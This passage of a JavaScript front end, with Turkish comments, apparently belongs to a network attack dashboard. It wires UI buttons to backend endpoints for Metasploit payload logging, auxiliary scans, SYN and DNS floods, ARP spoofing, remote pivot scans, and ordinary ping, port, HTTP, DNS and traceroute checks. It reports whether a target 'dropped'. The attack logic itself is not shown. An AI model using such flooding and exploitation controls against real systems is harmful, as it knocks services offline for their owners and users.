    // Üretilen gerçek komutu rapor havuzuna kaydet (dosya oluşturulmaz; salt kayıt).
    // Başarısızlık kullanıcı akışını bozmaz; yalnızca log'a yazılır.
    api('/api/metasploit/payload', {
      method: 'POST',
      body: {
        payload_type: payType,
        options: {
          lhost: lhost,
          lport: lport,
          platform: platform,
          arch: arch,
          file: file,
          command: cmd
        }
      }
    }).then(function (res) {
      if (res && res.error) clog('payload', 'Kayıt hatası: ' + res.error, 'err');
    }).catch(function (e) {
      clog('payload', 'Rapor kaydı başarısız: ' + e.message, 'warn');
    });
  } finally {
    btn('payload-btn',false);
  }
};

window.copyPayload = async function() {
  const out=$('payload-output');
  if(!out || !out.value.trim()) return;
  try {
    if(navigator.clipboard?.writeText) {
      await navigator.clipboard.writeText(out.value);
    } else {
      out.select();
      document.execCommand('copy');
    }
    clog('payload','Panoya kopyalandı','ok');
  } catch(e) {
    out.select();
    clog('payload',`Kopyalama hatası: ${e.message}`,'err');
  }
};

// ── AUXILIARY ────────────────────────────────────────────────────────────────
window.runAuxiliary = async function() {
  const sel    = $('aux-sel')?.value;
  const input  = $('aux-target')?.value?.trim();
  const target = input||sel;
  if(!target) { alert('Please select or enter a target'); return; }
  if(currentAuxTask) { clog('aux','Auxiliary modülü zaten çalışıyor','warn'); return; }
  const module = $('aux-module')?.value||'scanner_port';
  const consent = !!$('aux-consent')?.checked;
  const authorized = !!$('aux-authorized')?.checked;
  let opts={};
  try {
    opts=JSON.parse($('aux-opts')?.value||'{}');
  } catch(e) {
    setHTML('aux-status',`<span class="err">✗ Geçersiz JSON: ${esc(e.message)}</span>`);
    clog('aux',`Geçersiz modül seçenekleri: ${e.message}`,'err');
    return;
  }

  btn('aux-btn',true);
  stopBtn('aux-stop-btn',false);
  setHTML('aux-status',`<span class="sp"></span> ${esc(module)} çalışıyor...`);

  const data = await api('/api/msf',{method:'POST',body:{target,consent,authorized,options:{scan_type:module,...opts}}});
  if(data?.task_id) {
    const taskId = data.task_id;
    currentAuxTask = taskId;
    activeTasks[taskId]={tool:'aux',target,module};
    clog('aux',`Module ${module} başladı: ${target}`,'info');
    const iv=setInterval(async()=>{
      try {
        if(!currentAuxTask) { clearInterval(iv); return; }
        const tasks=await api('/api/tasks');
        const entry=tasks?.active?.find(t=>t.id===taskId);
        if(!entry || entry.status==='cancelled' || entry.cancel) {
          clearInterval(iv);
          if(entry?.status==='cancelled' || entry?.cancel) {
            handleAuxCancelled({task_id:taskId,target,module});
          } else {
            currentAuxTask=null; btn('aux-btn',false); stopBtn('aux-stop-btn',true);
            const res=await api(`/api/metasploit/auxiliary/${encodeURIComponent(taskId)}`);
            renderAuxResults(res?.status === 'not_found' ? { status:'completed', module, target, data:[] } : res);
          }
        }
      } catch(e) {
        clog('aux',`Durum sorgulama hatası: ${e.message}`,'err');
      }
    },800);
  } else {
    btn('aux-btn',false); stopBtn('aux-stop-btn',true);
    const reason=data?.reason||data?.error||'bilinmeyen hata';
    const detail=data?.detail?` — ${esc(String(data.detail))}`:'';
    if(data?.status==='denied') {
      setHTML('aux-status',`<span style="color:var(--r)">✗ Reddedildi: ${esc(reason)}${detail}</span>`);
      clog('aux',`Modül reddedildi (${reason}): ${target}`,'err');
    } else {
      setHTML('aux-status',`<span class="err">✗ Modül başlatılamadı${data?.error?' — '+esc(String(data.error)):''}</span>`);
    }
  }
};

window.stopAuxiliary = async function() {
  if(!currentAuxTask) { clog('aux','Aktif auxiliary modülü yok','warn'); return; }
  const res=await cancelTask(currentAuxTask);
  if(res?.status==='stopped') {
    setHTML('aux-status','<span style="color:var(--w)">⏹ Durduruluyor...</span>');
    clog('aux','⏹ Auxiliary modülü durduruluyor','warn');
  }
};

function handleAuxProgress(data) {
  if(!currentAuxTask || (data.task_id && data.task_id !== currentAuxTask)) return;
  const pct = data.progress != null ? Number(data.progress) : 0;
  setHTML('aux-status',
    `<span class="info">Port taraması: %${pct} · ${data.scanned||0}/${data.total||0}${data.current_port?` · port ${esc(String(data.current_port))}`:''}</span>`);
}

function handleAuxPortFound(data) {
  if(!currentAuxTask || (data.task_id && data.task_id !== currentAuxTask)) return;
  clog('aux',`Açık port ${data.port} — ${data.service||'unknown'}`,'ok');
}

function renderAuxResults(data) {
  if(!data) return;
  const raw = data.data;
  const status = data.status || 'completed';
  const module = data.module || 'aux';
  const duration = data.duration != null ? ` · ${Number(data.duration).toFixed(2)} sn` : '';

  let detail;
  if(Array.isArray(raw)) {
    detail = `${raw.length} kayıt`;
  } else if(raw && typeof raw === 'object') {
    if(raw.packets_sent != null) detail = `${raw.packets_sent} paket`;
    else if(raw.open_ports) detail = `${raw.open_ports.length} açık port`;
    else detail = `${Object.keys(raw).length} alan`;
  } else {
    detail = 'veri yok';
  }

  const summary = `${module} · ${status} · ${detail}${duration}`;
  const cls = status === 'cancelled' ? 'warn' : 'ok';
  const icon = status === 'cancelled' ? '⏹' : '✓';
  setHTML('aux-status',`<span class="${cls}">${icon} ${esc(summary)}</span>`);
  setHTML('aux-results',
    `<div style="font-size:10px;color:var(--td);margin-bottom:8px">${esc(summary)}</div>` +
    `<pre style="margin:0;white-space:pre-wrap;word-break:break-word">${esc(JSON.stringify(data,null,2))}</pre>`
  );
}

function handleAuxComplete(data) {
  if(!data) return;
  if(currentAuxTask && data.task_id && data.task_id !== currentAuxTask) return;
  currentAuxTask=null;
  btn('aux-btn',false);
  stopBtn('aux-stop-btn',true);
  renderAuxResults(data);
  clog('aux',`✓ ${data.module||'Auxiliary'} tamamlandı${data.target?' — '+data.target:''}`,'ok');
}

function handleAuxCancelled(data) {
  currentAuxTask=null;
  btn('aux-btn',false);
  stopBtn('aux-stop-btn',true);
  setHTML('aux-status','<span style="color:var(--w)">⏹ Modül durduruldu</span>');
  clog('aux',`⏹ ${data?.module||'Auxiliary'} durduruldu${data?.target?' — '+data.target:''}`,'warn');
}

// ── EXPLOIT ───────────────────────────────────────────────────────────────────
window.sendExploit = async function() {
  const sel    = $('exp-sel')?.value;
  const input  = $('exp-target')?.value?.trim();
  const target = input||sel;
  if(!target) { alert('Please select or enter a target'); return; }
  if(currentExploitTask) { clog('exploit','Aktif saldırı zaten var','warn'); return; }

  const type      = $('exp-type')?.value||'syn_flood';
  const port      = parseInt($('exp-port')?.value||80);
  const intensity = {low:100,medium:1000,high:10000}[$('exp-intensity')?.value||'medium'];

  btn('exp-btn',true);
  stopBtn('exp-stop-btn',false);
  setText('exp-target-status','ATTACKING');
  $('exp-target-status').style.color='var(--w)';
  setText('exp-packets-sent','0');
  setText('exp-duration','0s');
  setHTML('exp-status','<span class="sp"></span> Attack in progress...');
  const expc=$('exp-progress-container'); if(expc) expc.style.display='block';
  const expbar=$('exp-progress'); if(expbar) expbar.style.width='0%';

  const data = await api('/api/exploit/send',{method:'POST',body:{target,payload_type:type,options:{port,intensity}}});
  if(data?.task_id) {
    currentExploitTask=data.task_id;
    activeTasks[data.task_id]={tool:'exploit',target};
    clog('exploit',`Attack başladı: ${target} | ${type}`,'warn');
    let elapsed=0;
    const timer=setInterval(()=>{
      elapsed++;
      setText('exp-duration',elapsed+'s');
    },1000);
    const iv=setInterval(async()=>{
      const st=await api(`/api/exploit/status/${encodeURIComponent(currentExploitTask)}`);
      if(!st) return;
      if(st.status==='cancelled') {
        clearInterval(iv); clearInterval(timer);
        const taskId=currentExploitTask;
        currentExploitTask=null;
        btn('exp-btn',false); stopBtn('exp-stop-btn',true);
        handleExploitCancelled({...st,task_id:taskId});
      } else if(st.status==='completed'||st.status==='error') {
        clearInterval(iv); clearInterval(timer);
        currentExploitTask=null;
        btn('exp-btn',false); stopBtn('exp-stop-btn',true);
        handleExploitComplete(st);
      } else if(st.connections_attempted!=null) {
        setText('exp-packets-sent',st.connections_attempted);
      }
    },1000);
  } else { btn('exp-btn',false); stopBtn('exp-stop-btn',true); }
};

window.stopExploit = async function() {
  if(!currentExploitTask) { clog('exploit','Aktif saldırı yok','warn'); return; }
  const res=await cancelTask(currentExploitTask);
  if(res?.status==='stopped') {
    setText('exp-target-status','STOPPED');
    setHTML('exp-status','<span style="color:var(--w)">⏹ Durduruluyor...</span>');
    clog('exploit','⏹ Saldırı durduruluyor','warn');
  }
};

function handleExploitProgress(data) {
  if(!currentExploitTask || (data.task_id && data.task_id!==currentExploitTask)) return;
  const pct = data.progress != null ? Number(data.progress) : 0;
  setText('exp-packets-sent', data.sent||0);
  const box=$('exp-progress-container'); if(box) box.style.display='block';
  const bar=$('exp-progress'); if(bar) bar.style.width=`${Math.max(0,Math.min(100,pct))}%`;
  setHTML('exp-status',
    `<span class="info">${esc(data.type||'attack')}: %${pct} · ${data.sent||0}/${data.total||0}</span>`);
}

function handleExploitComplete(data) {
  btn('exp-btn',false);
  stopBtn('exp-stop-btn',true);
  const before = data.target_alive_before;
  const after  = data.target_alive_after;
  const statusText = before === false ? 'UNREACHABLE' : (after === false ? 'OFFLINE' : 'ONLINE');
  const color = before === false ? 'var(--w)' : (after === false ? 'var(--r)' : 'var(--g)');
  setText('exp-target-status', statusText);
  const st=$('exp-target-status'); if(st) st.style.color=color;
  setText('exp-packets-sent', data.packets_sent||data.connections_attempted||0);
  setText('exp-duration', data.duration != null ? `${Number(data.duration).toFixed(1)}s` : '0s');

  const box=$('exp-progress-container'); if(box) box.style.display='none';
  const summary = data.status === 'error'
    ? (data.error || data.note || 'Gerçek işlem başarısız')
    : (data.note && data.type === 'arp_spoof'
        ? data.note
        : (data.target_dropped ? 'Target dropped!' : `Attack completed · ${data.rate||0} paket/sn`));
  const cls = data.status === 'error' || data.target_dropped ? 'err' : 'ok';
  setHTML('exp-results',
    `<div style="font-size:10px;color:var(--td);margin-bottom:8px">${esc(summary)}</div>` +
    `<pre style="margin:0;white-space:pre-wrap;word-break:break-word">${esc(JSON.stringify(data,null,2))}</pre>`);
  setHTML('exp-status',`<span class="${cls}">${esc(summary)}</span>`);
  clog('exploit',`${data.type}: ${statusText} · ${data.packets_sent||0} paket`,'info');
}

function handleExploitCancelled(data) {
  btn('exp-btn',false);
  stopBtn('exp-stop-btn',true);
  setText('exp-target-status','STOPPED');
  const st=$('exp-target-status'); if(st) st.style.color='var(--w)';
  setText('exp-duration', data?.duration != null ? `${Number(data.duration).toFixed(1)}s` : '0s');
  const box=$('exp-progress-container'); if(box) box.style.display='none';
  setHTML('exp-results',`<pre style="margin:0;white-space:pre-wrap;word-break:break-word">${esc(JSON.stringify(data||{},null,2))}</pre>`);
  setHTML('exp-status','<span style="color:var(--w)">⏹ Saldırı durduruldu</span>');
  clog('exploit','⏹ Saldırı durduruldu','warn');
}

// ── FLOOD ─────────────────────────────────────────────────────────────────────
window.updateFloodType = function() {
  const type=$('flood-type')?.value||'tcp_syn';
  const portField=$('flood-port');
  const domainField=$('flood-domain-field');
  if(type==='dns_flood') {
    if(portField && (portField.value==='80' || portField.value==='')) portField.value='53';
    if(domainField) domainField.style.display='block';
  } else {
    if(domainField) domainField.style.display='none';
  }
};

window.startFlood = async function() {
  const sel    = $('flood-sel')?.value;
  const input  = $('flood-target')?.value?.trim();
  const target = input||sel;
  if(!target) { alert('Please select or enter a target'); return; }
  if(floodJobId) { clog('flood','Aktif flood zaten var','warn'); return; }

  const type      = $('flood-type')?.value||'tcp_syn';
  const duration  = parseInt($('flood-duration')?.value||30);
  const intensity = parseInt($('flood-intensity')?.value||1000);
  const port      = parseInt($('flood-port')?.value||80);
  const consent   = !!$('flood-consent')?.checked;
  const authorized = !!$('flood-authorized')?.checked;

  btn('flood-btn',true);
  stopBtn('flood-stop',false);
  setText('flood-sent','0'); setText('flood-rate','0');
  setText('flood-timer',`Running ${duration}s...`);
  setProgress('flood-progress',0);
  setText('flood-target-state','ONLINE');
  const fs=$('flood-target-state'); if(fs) fs.style.color='var(--g)';
  setText('flood-latency','-- ms');
  setText('flood-loss','0%');
  setHTML('flood-log','Starting flood...');

  const payload={target,type,duration,intensity,port,consent,authorized};
  if(type==='dns_flood') {
    payload.dns_domain=$('flood-dns-domain')?.value?.trim()||'';
  }
  const data=await api('/api/flood/start',{method:'POST',body:payload});
  if(data?.job_id) {
    floodJobId=data.job_id;
    clog('flood',`Flood başladı: ${target} | ${type} | ${duration}s`,'warn');
    let elapsed=0;
    if(floodTimer) clearInterval(floodTimer);
    // Yalnızca geçen süre sayacı; ilerleme çubuğu yalnızca backend
    // flood_progress olaylarıyla güncellenir (sahte zamanlayıcı yok).
    floodTimer=setInterval(()=>{
      elapsed++;
      setText('flood-timer',`${elapsed}s / ${duration}s`);
      if(elapsed>=duration) { clearInterval(floodTimer); floodTimer=null; }
    },1000);
  } else {
    btn('flood-btn',false); stopBtn('flood-stop',true);
    const reason=data?.reason||data?.error||'bilinmeyen hata';
    const detail=data?.detail?` — ${esc(String(data.detail))}`:'';
    if(data?.status==='denied') {
      setText('flood-target-state','DENIED');
      const fs=$('flood-target-state'); if(fs) fs.style.color='var(--r)';
      setHTML('flood-log',`<span style="color:var(--r)">Flood reddedildi: ${esc(reason)}${detail}</span>`);
      clog('flood',`Flood reddedildi: ${reason}`,'err');
    } else {
      setHTML('flood-log',`<span style="color:var(--r)">Flood başlatılamadı: ${esc(reason)}${detail}</span>`);
      clog('flood',`Flood başlatılamadı: ${reason}`,'err');
    }
  }
};

window.stopFlood = async function() {
  if(!floodJobId) { clog('flood','Aktif flood yok','warn'); return; }
  const res=await cancelTask(floodJobId);
  if(res?.status==='stopped') {
    if(floodTimer) { clearInterval(floodTimer); floodTimer=null; }
    btn('flood-btn',false);
    stopBtn('flood-stop',true);
    setText('flood-timer','Stopped');
    const count = Number(res?.count||0);
    const extra = Number(res?.remaining||0) > 0 ? ` · kalan: ${res.remaining}` : '';
    setHTML('flood-log',`⏹ Flood durduruldu · durdurulan iş parçacığı: ${count}${extra}`);
    clog('flood',`⏹ Flood durduruldu · iş parçacığı: ${count}`,'warn');
  } else {
    const reason = res?.status || 'bilinmeyen';
    setHTML('flood-log',`<span style="color:var(--w)">Flood durdurma tamamlanamadı: ${esc(reason)}</span>`);
    clog('flood',`Flood durdurma tamamlanamadı: ${reason}`,'err');
  }
};

function handleFloodProgress(data) {
  if(!floodJobId || (data.job_id && data.job_id!==floodJobId)) return;
  const pct = data.progress != null ? Number(data.progress) : 0;
  setText('flood-sent', data.sent||0);
  setText('flood-rate', data.rate||0);
  setText('flood-timer', `${Number(data.elapsed||0).toFixed(1)}s / ${data.duration||0}s`);
  setProgress('flood-progress', pct);
}

function handleFloodComplete(data) {
  if(floodTimer) { clearInterval(floodTimer); floodTimer=null; }
  floodJobId=null;
  btn('flood-btn',false);
  stopBtn('flood-stop',true);
  setText('flood-sent',  data.packets_sent||0);
  setText('flood-rate',  data.req_per_sec||0);
  setText('flood-timer', data.duration_actual != null ? `${Number(data.duration_actual).toFixed(1)}s` : 'Complete');
  setProgress('flood-progress',100);

  const before = data.target_reachable_before;
  const after  = data.target_alive_after;
  const statusText = before === false ? 'UNREACHABLE'
                   : (before == null ? 'UNKNOWN'
                   : (after === false ? 'OFFLINE' : (after == null ? 'UNKNOWN' : 'ONLINE')));
  const color = (before === false || before == null) ? 'var(--w)'
              : (after === false ? 'var(--r)' : (after == null ? 'var(--w)' : 'var(--g)'));
  setText('flood-target-state', statusText);
  const ts=$('flood-target-state'); if(ts) ts.style.color=color;

  if(data.latency_after_ms != null && Number.isFinite(Number(data.latency_after_ms))) {
    setText('flood-latency', `${Number(data.latency_after_ms).toFixed(1)} ms`);
  } else if(data.latency_ms != null && Number.isFinite(Number(data.latency_ms))) {
    setText('flood-latency', `${Number(data.latency_ms).toFixed(1)} ms`);
  }
  if(data.packet_loss_after_pct != null) setText('flood-loss', `${Number(data.packet_loss_after_pct).toFixed(0)}%`);
  else if(data.packet_loss_pct != null) setText('flood-loss', `${Number(data.packet_loss_pct).toFixed(0)}%`);

  const summary = data.target_dropped ? 'Target dropped!' :
                  (statusText === 'UNREACHABLE' ? 'Target unreachable before test' :
                  (statusText === 'UNKNOWN' ? 'Target reachability undetermined' : 'Flood completed'));
  const cls = data.target_dropped ? 'err' : 'ok';
  setHTML('flood-log',
    `<div style="font-size:10px;color:var(--td);margin-bottom:8px">${esc(summary)}</div>` +
    `<pre style="margin:0;white-space:pre-wrap;word-break:break-word">${esc(JSON.stringify(data,null,2))}</pre>`);
  clog('flood',`Flood tamamlandı: ${data.packets_sent} paket · ${statusText}`,'info');
}

function handleFloodCancelled(data) {
  if(floodTimer) { clearInterval(floodTimer); floodTimer=null; }
  floodJobId=null;
  btn('flood-btn',false);
  stopBtn('flood-stop',true);
  setText('flood-sent', data.packets_sent||0);
  setText('flood-rate', data.req_per_sec||0);
  setText('flood-timer', data.duration_actual != null ? `Stopped · ${Number(data.duration_actual).toFixed(1)}s` : 'Stopped');
  setText('flood-target-state','STOPPED');
  const ts=$('flood-target-state'); if(ts) ts.style.color='var(--w)';
  setHTML('flood-log',`<pre style="margin:0;white-space:pre-wrap;word-break:break-word">⏹ Flood durduruldu\n${esc(JSON.stringify(data||{},null,2))}</pre>`);
  clog('flood',`⏹ Flood durduruldu (${data?.packets_sent||0} paket)`,'warn');
}

// ── REMOTE SCAN ───────────────────────────────────────────────────────────────
window.startRemoteScan = async function() {
  const target = $('remote-ip')?.value?.trim();
  if(!target) { alert('Please enter remote IP'); return; }
  if(currentRemoteTask) { clog('remote','Remote tarama zaten çalışıyor','warn'); return; }

  btn('remote-btn',true);
  stopBtn('remote-stop-btn',false);
  setProgress('stage-connect',0); setProgress('stage-port',0);
  setProgress('stage-service',0); setProgress('stage-internal',0);
  setHTML('remote-results','<span class="sp"></span> Scanning...');

  const opts={traceroute:true,port_scan:true,type:$('remote-type')?.value||'basic'};
  const username=$('remote-user')?.value?.trim()||'';
  const password=$('remote-pass')?.value||'';
  if(username) { opts.username=username; opts.password=password; }
  const data=await api('/api/remote',{method:'POST',body:{target,options:opts}});
  if(data?.task_id) {
    currentRemoteTask=data.task_id;
    activeTasks[data.task_id]={tool:'remote',target};
    clog('remote',`Remote scan: ${target}${username?' · pivot user '+username:''}`,'info');
    const iv=setInterval(async()=>{
      const tasks=await api('/api/tasks');
      const entry=tasks?.active?.find(t=>t.id===currentRemoteTask);
      if(!entry || entry.status==='cancelled') {
        clearInterval(iv);
        if(entry?.status==='cancelled') handleRemoteCancelled({task_id:currentRemoteTask,target});
        else {
          // Görev kayboldu; ilerlemeyi tahmin etme. Son gelen remote_stage
          // olayının değeri korunur.
          currentRemoteTask=null; btn('remote-btn',false); stopBtn('remote-stop-btn',true);
          clog('remote','Remote görevi sonlandı; son alınan aşama durumu korunuyor','warn');
        }
      }
    },1000);
  } else { btn('remote-btn',false); stopBtn('remote-stop-btn',true); }
};

window.stopRemoteScan = async function() {
  if(!currentRemoteTask) { clog('remote','Aktif remote tarama yok','warn'); return; }
  const res=await cancelTask(currentRemoteTask);
  if(res?.status==='stopped') {
    setHTML('remote-results','<span style="color:var(--w)">⏹ Durduruluyor...</span>');
    clog('remote','⏹ Remote tarama durduruluyor','warn');
  }
};

function applyRemoteStages(stages) {
  const map={connect:'stage-connect',port:'stage-port',service:'stage-service',internal:'stage-internal'};
  (stages||[]).forEach(s=>{
    const id=map[s.step]; if(!id) return;
    const p=s.progress != null ? Number(s.progress)
      : (s.status==='completed'||s.status==='success'||s.status==='skipped') ? 100 : 0;
    setProgress(id,p);
  });
}

function handleRemoteStage(data) {
  if(!currentRemoteTask || (data.task_id && data.task_id!==currentRemoteTask)) return;
  const map={connect:'stage-connect',port:'stage-port',service:'stage-service',internal:'stage-internal'};
  const id=map[data.stage];
  if(id && data.progress != null) setProgress(id,Number(data.progress));
  if(['failed','error','auth_failed'].includes(data.status)) {
    clog('remote',`${data.stage}: ${data.status}`,'err');
  }
}

function handleRemoteComplete(data) {
  currentRemoteTask=null;
  btn('remote-btn',false);
  stopBtn('remote-stop-btn',true);
  applyRemoteStages(data.stages);
  setHTML('remote-results',`<pre style="white-space:pre-wrap;word-break:break-word">${esc(JSON.stringify(data,null,2))}</pre>`);
  const pivot=data.internal_network;
  const note=pivot?.status||'pivot yok';
  clog('remote',`Remote scan tamamlandı: ${data.target} · ${data.status} · pivot: ${note}`,data.status==='error'?'err':'ok');
}

function handleRemoteCancelled(data) {
  currentRemoteTask=null;
  btn('remote-btn',false);
  stopBtn('remote-stop-btn',true);
  applyRemoteStages(data.stages||[]);
  setHTML('remote-results',`<div style="color:var(--w)">⏹ Remote tarama durduruldu${data?.target?' — '+esc(data.target):''}</div>`);
  clog('remote',`⏹ Remote tarama durduruldu${data?.target?' — '+data.target:''}`,'warn');
}

// ── PING ─────────────────────────────────────────────────────────────────────
window.doPing = async function() {
  const sel    = $('ping-sel')?.value;
  const input  = $('ping-target')?.value?.trim();
  const target = input||sel;
  if(!target) { alert('Please enter or select a target'); return; }

  const count = parseInt($('ping-count')?.value||10);
  btn('ping-btn',true);

  const data=await api('/api/test/ping',{method:'POST',body:{target,count}});
  btn('ping-btn',false);
  if(!data) return;

  const out=$('ping-out');
  if(out) out.textContent=data.output||'No output';

  setText('ping-avg',  data.avg_ms!=null?data.avg_ms.toFixed(1):'--');
  setText('ping-loss', data.loss_percent!=null?data.loss_percent+'%':'--');

  const times=data.times||[];
  const jitter=times.length>1
    ? (times.slice(1).reduce((s,v,i)=>s+Math.abs(v-times[i]),0)/(times.length-1)).toFixed(1)
    : '--';
  setText('ping-jitter', jitter!=='--'?jitter+'ms':'--');

  pingHistory=times;
  drawPingChart(times);
  clog('ping',`${target} → avg: ${data.avg_ms?.toFixed(1)}ms, loss: ${data.loss_percent}%`,
    data.loss_percent===0?'ok':'warn');
  // Console'a da yaz
  const console_el=$('ping-console');
  if(console_el&&data.output) {
    const empty=console_el.querySelector('.con-empty');
    if(empty) empty.remove();
    const pre=document.createElement('pre');
    pre.style.cssText='color:var(--t);font-size:11px;white-space:pre-wrap';
    pre.textContent=data.output;
    console_el.appendChild(pre);
    console_el.scrollTop=console_el.scrollHeight;
  }
};

window.doContinuousPing = function() {
  if(continuousPingTimer) {
    clearInterval(continuousPingTimer);
    continuousPingTimer=null;
    btn('ping-cont-btn',false);
    setText('ping-cont-btn','⟳ Continuous');
    return;
  }
  const target=$('ping-target')?.value?.trim()||$('ping-sel')?.value;
  if(!target) { alert('Please enter a target'); return; }
  setText('ping-cont-btn','■ Stop');
  continuousPingTimer=setInterval(()=>window.doPing(),3000);
  window.doPing();
};

// ── PORT SCAN ─────────────────────────────────────────────────────────────────
const PORT_PRESETS={
  common:'22,80,443,3389,8080',
  web:'80,443,8080,8443,3000,5000,8000,9000',
  db:'3306,5432,27017,6379,1433,1521,9200',
  full:'1-1024',
  custom:''
};

window.updatePortPreset = function() {
  const v=$('port-preset')?.value;
  if(v&&PORT_PRESETS[v]) setVal('port-list',PORT_PRESETS[v]);
};

let currentPortScan = null;

function renderPortResults(data) {
  if(!data) return;
  const open = data.open_ports||[];
  const all  = data.ports||[];
  setText('port-open',    open.length);
  setText('port-closed',  all.filter(p=>p.status==='closed').length);
  setText('port-filtered',all.filter(p=>p.status==='filtered').length);

  const chips=$('port-chips');
  if(chips) chips.innerHTML=open.map(p=>`<span class="chip open">${p.port}/${p.service}</span>`).join('');

  const cancelled = data.status === 'cancelled';
  clog('port', cancelled
    ? `Port scan durduruldu — ${open.length} açık port (${data.duration||0}s)`
    : `${data.target||''}: ${open.length} open ports in ${data.duration||'?'}s`,
    cancelled ? 'warn' : (open.length ? 'ok' : 'info'));
  if(!cancelled) open.forEach(p=>clog('port',`${p.port}/tcp OPEN ${p.service||''}`,'ok'));
}

window.doPortScan = async function() {
  const sel    = $('port-sel')?.value;
  const input  = $('port-target')?.value?.trim();
  const target = input||sel;
  if(!target) { alert('Please enter or select a target'); return; }

  const ports=$('port-list')?.value||'22,80,443';
  btn('port-btn',true);
  const stopBtn=$('port-stop-btn'); if(stopBtn) stopBtn.disabled=false;
  setHTML('port-chips','');
  setText('port-open','0'); setText('port-closed','0'); setText('port-filtered','0');

  try {
    const started = await api('/api/test/portscan',{method:'POST',body:{target,ports}});
    if(!started?.scan_id) throw new Error('Tarama başlatılamadı');
    currentPortScan = started.scan_id;
    clog('port',`Port scan başlatıldı (${started.total||'?'} port)`,'info');

    const timer = setInterval(async () => {
      if(!currentPortScan) { clearInterval(timer); return; }
      try {
        const data = await api(`/api/test/portscan/status/${currentPortScan}`);
        if(!data) return;
        if(data.status === 'completed' || data.status === 'cancelled') {
          clearInterval(timer);
          renderPortResults(data);
          btn('port-btn',false);
          const sb=$('port-stop-btn'); if(sb) sb.disabled=true;
          currentPortScan=null;
        } else {
          setText('port-open',(data.open_ports||[]).length);
        }
      } catch(e) {
        clearInterval(timer);
        clog('port',`Status hatası: ${e.message}`,'err');
      }
    }, 500);
  } catch(e) {
    btn('port-btn',false);
    const sb=$('port-stop-btn'); if(sb) sb.disabled=true;
    clog('port',`Port scan hatası: ${e.message}`,'err');
  }
};

window.stopPortScan = async function() {
  if(!currentPortScan) { clog('port','Aktif port taraması yok','warn'); return; }
  try {
    await api(`/api/test/portscan/cancel/${currentPortScan}`,{method:'POST'});
    clog('port','Port scan durduruldu','warn');
  } catch(e) {
    clog('port',`Durdurma hatası: ${e.message}`,'err');
  }
};

// ── HTTP TEST ─────────────────────────────────────────────────────────────────
window.doHTTPTest = async function() {
  const url=$('http-url')?.value?.trim();
  if(!url) { alert('Please enter a URL'); return; }
  btn('http-btn',true);

  const data=await api('/api/test/http',{method:'POST',body:{url}});
  btn('http-btn',false);
  if(!data) return;

  const code=data.status||data.status_code||0;
  setText('http-status',code||'ERR');
  $('http-status').style.color=code>=200&&code<300?'var(--g)':code>=300&&code<400?'var(--w)':'var(--r)';
  setText('http-time',(data.response_time_ms||data.response_ms||'--')+'ms');
  setText('http-ssl',data.ssl?'✓ Yes':'No');

  const c=$('http-console');
  if(c){
    const empty=c.querySelector('.con-empty'); if(empty) empty.remove();
    const pre=document.createElement('pre');
    pre.style.cssText='color:var(--t);font-size:11px;white-space:pre-wrap';
    pre.textContent=JSON.stringify(data,null,2);
    c.appendChild(pre); c.scrollTop=c.scrollHeight;
  }
  clog('http',`${url} → ${code} in ${data.response_time_ms||data.response_ms||'?'}ms`,
    code>=200&&code<400?'ok':'err');
};

window.doHTTPBoth = async function() {
  const url=$('http-url')?.value?.trim();
  if(!url) { alert('Please enter a URL'); return; }
  const base=url.replace(/^https?:\/\//,'');
  const c=$('http-console');
  if(c){const empty=c.querySelector('.con-empty');if(empty)empty.remove();}
  for(const scheme of ['http','https']){
    const data=await api('/api/test/http',{method:'POST',body:{url:`${scheme}://${base}`}});
    if(data) clog('http',`[${scheme.toUpperCase()}] ${data.status||data.status_code} | ${data.response_time_ms||data.response_ms}ms | ${data.server||'?'}`,'info');
  }
};

// ── TRACEROUTE ────────────────────────────────────────────────────────────────
window.doTraceroute = async function() {
  const sel    = $('trace-sel')?.value;
  const input  = $('trace-target')?.value?.trim();
  const target = input||sel;
  if(!target) { alert('Please enter or select a target'); return; }

  btn('trace-btn',true);
  setHTML('trace-hops','<div style="padding:40px;text-align:center;color:var(--td)"><span class="sp"></span> Tracing...</div>');

  const data=await api('/api/test/traceroute',{method:'POST',body:{target}});
  btn('trace-btn',false);
  if(!data) return;

  const hops=data.hops||[];
  const c=$('trace-hops');
  if(!c) return;
  if(!hops.length){c.innerHTML='<div class="dim" style="padding:32px;text-align:center">No hops found</div>';return;}

  const maxMs=Math.max(...hops.map(h=>h.ms||0),1);
  c.innerHTML=hops.map(h=>{
    const pct=h.ms?Math.min((h.ms/maxMs)*100,100):0;
    const col=h.ms>200?'var(--r)':h.ms>80?'var(--w)':'var(--g)';
    return `<div class="hop">
      <div class="hn">${h.hop}</div>
      <div class="hi">${h.ip||'*'}</div>
      <div class="bar-w"><div class="bar-f" style="width:${pct}%;background:${col}"></div></div>
      <div class="hm" style="color:${col}">${h.ms?h.ms+' ms':'*'}</div>
    </div>`;
  }).join('');
  clog('traceroute',`${target}: ${hops.length} hops, max ${maxMs}ms`,'info');
};

// ── DNS ───────────────────────────────────────────────────────────────────────
window.doDNSLookup = async function() {
  const domain=$('dns-domain')?.value?.trim();
  if(!domain) { alert('Please enter a domain'); return; }
  btn('dns-btn',true);

  const data=await api('/api/test/dns',{method:'POST',body:{domain}});
  btn('dns-btn',false);
  if(!data) return;

  const records=data.records||{};
  const allRecords=Object.values(records).flat();
  setText('dns-count',allRecords.length);
  setText('dns-time',data.ms?data.ms+'ms':'--');
  setText('dns-ptr',(data.ptr&&data.ptr.length)?data.ptr[0]:'--');

  const c=$('dns-console');
  if(c){
    const empty=c.querySelector('.con-empty');if(empty)empty.remove();
    const pre=document.createElement('pre');
    pre.style.cssText='color:var(--t);font-size:11px;white-space:pre-wrap';
    let txt=`Domain: ${domain}\n\n`;
    Object.entries(records).forEach(([type,vals])=>{
      if(vals?.length) txt+=`${type.padEnd(6)}: ${vals.join(', ')}\n`;
    });
    if(data.ptr?.length) txt+=`\nPTR   : ${data.ptr.join(', ')}\n`;
    pre.textContent=txt;
    c.appendChild(pre); c.scrollTop=c.scrollHeight;
  }
  clog('dns',`${domain}: ${allRecords.length} records`,'info');
};

// ── SECURITY ──────────────────────────────────────────────────────────────────
window.doSecurityCheck = async function() {
  const sel    = $('sec-sel')?.value;
  const input  = $('sec-target')?.value?.trim();
  const target = input||sel;
  if(!target) { alert('Please select or enter a target'); return; }
  if(currentSecurityTask) { clog('security','Güvenlik kontrolü zaten çalışıyor','warn'); return; }

  btn('sec-btn',true);
  stopBtn('sec-stop-btn',false);
  const data=await api('/api/security',{method:'POST',body:{target}});
  if(data?.task_id) {
    currentSecurityTask=data.task_id;
    clog('security',`Security check: ${target}`,'info');
    const iv=setInterval(async()=>{
      const tasks=await api('/api/tasks');
